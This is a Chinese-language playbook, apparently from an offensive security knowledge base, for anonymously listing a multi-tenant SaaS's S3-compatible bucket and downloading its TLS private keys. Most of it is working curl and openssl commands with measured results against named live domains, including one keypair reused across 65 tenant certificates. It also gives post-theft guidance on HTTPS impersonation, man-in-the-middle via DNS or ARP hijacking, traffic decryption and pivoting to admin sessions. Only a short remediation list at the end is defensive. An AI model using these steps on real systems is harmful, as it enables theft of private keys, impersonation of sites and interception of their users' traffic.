# S3 兼容静态桶 siteadmin/certificate/ 匿名下载全站 TLS 私钥

同源条目：`whitelabel-saas-oss-devtest-bucket-anon-list-tenant-siteadmin`（同桶、同匿名读原语，
那条覆盖租户目录与后台导出测绘）。本条只打 `siteadmin/certificate/` 这一个目录，
目标是拿到可用的 TLS 私钥资产。

## 0. 前置

- 多租户 SaaS（白标博彩/电商同型）把「静态资源 + 后台导出 + 站点证书」放在同一个 S3 兼容桶里，
  通过 `<bucket>.<static-domain>` 形式的静态前缀域对外。
- 桶策略允许匿名 `s3:ListObjectsV2` + `s3:GetObject`（开发/测试桶最常见，桶名带 `dev` / `test` 是信号）。
- 只需要 HTTP 客户端 + `openssl`，零凭据。

## 1. 列举证书目录（零凭据定性）

```bash
B=https://<bucket-host>          # 例：https://<bucket>.<static-domain>
UA="${ARTEX_UA:-Mozilla/5.0}"

curl -s "$B/?list-type=2&max-keys=1000&prefix=siteadmin/certificate/" \
     -H "User-Agent: $UA" -o certs.xml -w '%{http_code} %{size_download}\n'

grep -o '<Name>[^<]*' certs.xml | head -1
grep -o '<Key>[^<]*</Key>' certs.xml | sed 's/<[^>]*>//g' > cert_keys.txt
wc -l cert_keys.txt
grep -c '\.key$' cert_keys.txt
grep -c '\.crt$' cert_keys.txt
```

判据：
- `HTTP 200` + `<ListBucketResult><Name>...</Name>` → 匿名列举成立。
- 实测：前缀内 937 个对象，`.key` 326 / `.crt` 471。
- `IsTruncated=true` 时用 `continuation-token=<NextContinuationToken>` 翻页。

## 2. 匿名取私钥

目录布局有两种，都要试：
- 平铺：`siteadmin/certificate/0QE6cg5.co.key`
- 子目录：`siteadmin/certificate/company046169/cg5.co.key`

```bash
curl -s -o site.key -w '%{http_code} %{size_download}\n' \
  "$B/siteadmin/certificate/<name>.key"
head -1 site.key      # -----BEGIN PRIVATE KEY-----   或   -----BEGIN RSA PRIVATE KEY-----
openssl pkey -in site.key -noout -text | head -5     # 能解析即真私钥
```

实测：`0QE6cg5.co.key` → HTTP 200 / 1709B，首行 `-----BEGIN PRIVATE KEY-----`（PKCS8 RSA 2048）；
另一布局 `company046169/cg5.co.key` 同为 200 / 1709B。样本里 22/25 为明文 PEM，大小在 1.6–1.7KB 区间。

## 3. 取对应证书并校验配对（关键判据）

```bash
curl -s -o site.crt -w '%{http_code} %{size_download}\n' \
  "$B/siteadmin/certificate/<certname>.crt"

# 公钥派生值比对：PKCS8 / PKCS1 私钥都适用，比 modulus 更稳
openssl pkey -in site.key -pubout | openssl md5
openssl x509 -in site.crt -pubkey -noout | openssl md5
```

两个 md5 相同 ⇒ 私钥与证书成对，泄露的是真可用私钥，不是占位/测试件。

（等价写法，老脚本沿用）：
```bash
openssl x509 -in site.crt -noout -subject -dates -modulus | md5sum
openssl pkey -in site.key -noout -modulus | md5sum
```

实测：`CN=*.cg5.co`，notBefore `Aug 18 01:53:24 2021 GMT`，notAfter `Sep 19 01:53:24 2022 GMT`，
modulus md5 均为 `fca17adc8e3847d347f45a9b0f82d97c`。

同时看 `subject`/`X509v3 Subject Alternative Name`，通配符证书（`*.xxx.com`）价值最高，
一把 key 覆盖该域的任意子域。

## 4. 阴性对照（必做）

```bash
curl -s -o /dev/null -w '%{http_code}\n' -H "Range: bytes=0-20" \
  "$B/siteadmin/zzz-i3980-notexist.zip"          # 期望 404 + <Code>NoSuchKey</Code>
curl -s -o /dev/null -w '%{http_code}\n' "$B/siteadmin/apisite/"   # 期望 403
```

`certificate/` 返回 200 而随机键 404、同族前缀 403 ⇒ 200 不是 CDN/SPA 兜底页造成的假阳性。

> 本机若挂了系统/mitm 代理，一律 `curl --noproxy '*'` 直连，否则代理页/502 会污染判据。

## 5. 批量评估影响面

```bash
# 明文比例抽样
i=0
while read -r k; do
  case "$k" in *.key) ;; *) continue;; esac
  hdr=$(curl -s -r 0-40 "$B/$k" -H "User-Agent: $UA" | head -c 40)
  case "$hdr" in *BEGIN*) echo "PEM $k";; *) echo "NON-PEM $k";; esac
  i=$((i+1)); [ $i -ge 25 ] && break
done < cert_keys.txt

# 覆盖域统计
grep -o '<Key>[^<]*\.crt</Key>' certs.xml | sed 's/<[^>]*>//g' \
  | sed 's#.*/##; s#^[0-9A-Za-z]\{4\}##' | sort -u | wc -l
```

实测：25 个 `.key` 中 22 个含 `BEGIN`（其余为传输抖动），无错误页；
证书覆盖 75 个站点域，头部为 `dnsv44.com` 86、`136911.top` 32、`zhengdkfvip.com` 20、`fuqiangvip02.com` 14；
`dnsv44.com` / `fuqiangvip02.com` / `zhengdkfvip.com` 三组也完成私钥-证书配对。

## 5b. 密钥复用面评估：一把 key 对 N 张证书（决定危害等级的关键一步）

单站点私钥泄露只值一个域；**同一平台复用同一 keypair 时，一把 key 值 N 个租户域**。
判据不看 modulus 配对，而是按「公钥指纹」分组：

```bash
B=https://<bucket-host>; UA="${ARTEX_UA:-Mozilla/5.0}"
mkdir -p crt key
grep -o '<Key>[^<]*\.crt</Key>' certs.xml | sed 's/<[^>]*>//g' > crts.txt
grep -o '<Key>[^<]*\.key</Key>' certs.xml | sed 's/<[^>]*>//g' > keys.txt

# 1) 全量拉证书（量大可并发，加 --noproxy '*'）
while read -r k; do
  curl -s --noproxy '*' -H "User-Agent: $UA" -o "crt/$(basename "$k")" "$B/$k"
done < crts.txt

# 2) 每张证书算公钥指纹 + CN
for f in crt/*.crt; do
  fp=$(openssl x509 -in "$f" -pubkey -noout 2>/dev/null | openssl md5 | awk '{print $NF}')
  cn=$(openssl x509 -in "$f" -noout -subject 2>/dev/null | sed 's/.*CN *= *//')
  echo "$fp $cn $f"
done | sort > crt_fp.txt

# 3) 私钥公钥指纹
openssl pkey -in key/<name>.key -pubout | openssl md5

# 4) 分组统计：一个指纹命中几张、命中哪些 CN
awk '{print $1}' crt_fp.txt | sort | uniq -c | sort -rn | head
awk -v fp=<私钥指纹> '$1==fp {print $2}' crt_fp.txt | sort -u | wc -l
```

实测（2026-11-12，task#33 / finding#162）：
- 私钥 `siteadmin/certificate/0QE6cg5.co.key` 公钥 md5 = `723754ab159bd1cf0f2e68606b55f913`；
- 65 张 `*.cg5.co` 证书（`0TRHcg5.co.crt`、`1OVIcg5.co.crt`、`33FBcg5.co.crt` … `ZFAXcg5.co.crt`，
  全部 `CN=*.cg5.co`，Let's Encrypt）公钥 md5 全部等于该值；
- 结论：平台对所有 `cg5.co` 子域**复用同一 keypair**，下载一把私钥即可冒充/解密 65 个租户域。

> 反向情形同样要记：若各证书公钥指纹互不相同，则一把 key 只对应一个域，危害按单站点评估，别把数量当放大。

## 6. 私钥拿到之后能做什么

1. **HTTPS 冒充 / 中间人**：本地起 `nginx` 或 `openssl s_server -cert site.crt -key site.key`，
   配合 DNS 劫持、DNS rebinding、内网 ARP 投毒或上游链路劫持，即可对信任该证书的客户端扮演对应域名。
2. **解密历史流量**：仅对使用 RSA 静态密钥交换的套件（`TLS_RSA_WITH_AES_*`）有效，
   用 `openssl s_server`+`-keylogfile` 不行，正确做法是用私钥解 ClientKeyExchange 的预主密钥；
   现代 ECDHE 套件不可解。
3. **证书过期不等于无用**：客户端不校验有效期、或存在自定义信任库/内部 CA/移动端 pinning 缺失时，
   过期证书照样能被接受；同 CA 续签同密钥时更直接复用。
4. **横向**：证书里的 SAN/CN 就是这套 SaaS 的租户域名清单，可继续对其它租户做身份冒充与钓鱼面评估。
5. **进后台联动**：私钥本身不直接给后台权限，但可配合 cookie 域伪造、同域恶意资源投毒、
   或解密本域明文会话拿到后台 ticket —— 打后台任务里当「凭据/会话获取」的一环用。

## 7. 失败原因对照

| 现象 | 原因 |
|---|---|
| `403 AccessDenied` | 桶策略关闭了匿名 ListBucket；改试 `GET /?prefix=siteadmin/certificate/`、`HEAD /`、`GET /?acl` |
| `403 NoSuchBucket` | 桶名/静态域不匹配，换 `<bucket>.s3.<region>.amazonaws.com` 或 `<bucket>.oss-accelerate.aliyuncs.com` |
| `200` 但 body 是 HTML | SPA/CDN 兜底页；用随机键看是否 404 `NoSuchKey` |
| 私钥头是 `-----BEGIN ENCRYPTED PRIVATE KEY-----` | 私钥带口令，需要口令才能用；先找同目录 `.pwd`/配置里的口令 |
| 公钥/ modulus 不一致 | 该 `.crt` 与 `.key` 不是一对，按文件名/CN 重新配对，不要凭文件名直接下结论 |
| 换了对象名就 404 | 证书平铺在 `certificate/` 根下，而私钥在 `certificate/companyNNNNNN/` 子目录（或反之），按列举结果取全路径 |
| 走本机 mitm 代理后结果异常 | 加 `--noproxy '*'` 直连 |

## 8. 修复要点

- 桶策略删除 `Principal:*` 的 `s3:ListBucket` / `s3:GetObject`，改为仅 CDN 回源角色可读；
- 证书私钥不入对象存储，改由 KMS/Secrets Manager 托管，后台只存证书链；
- 禁止跨租户复用 keypair：每租户独立密钥，泄露面收敛到单域；
- 已泄露私钥的域名全部重签并吊销旧证书（OCSP/CRL），轮换密钥对；
- 对 `siteadmin/*` 前缀做统一鉴权与访问日志审计。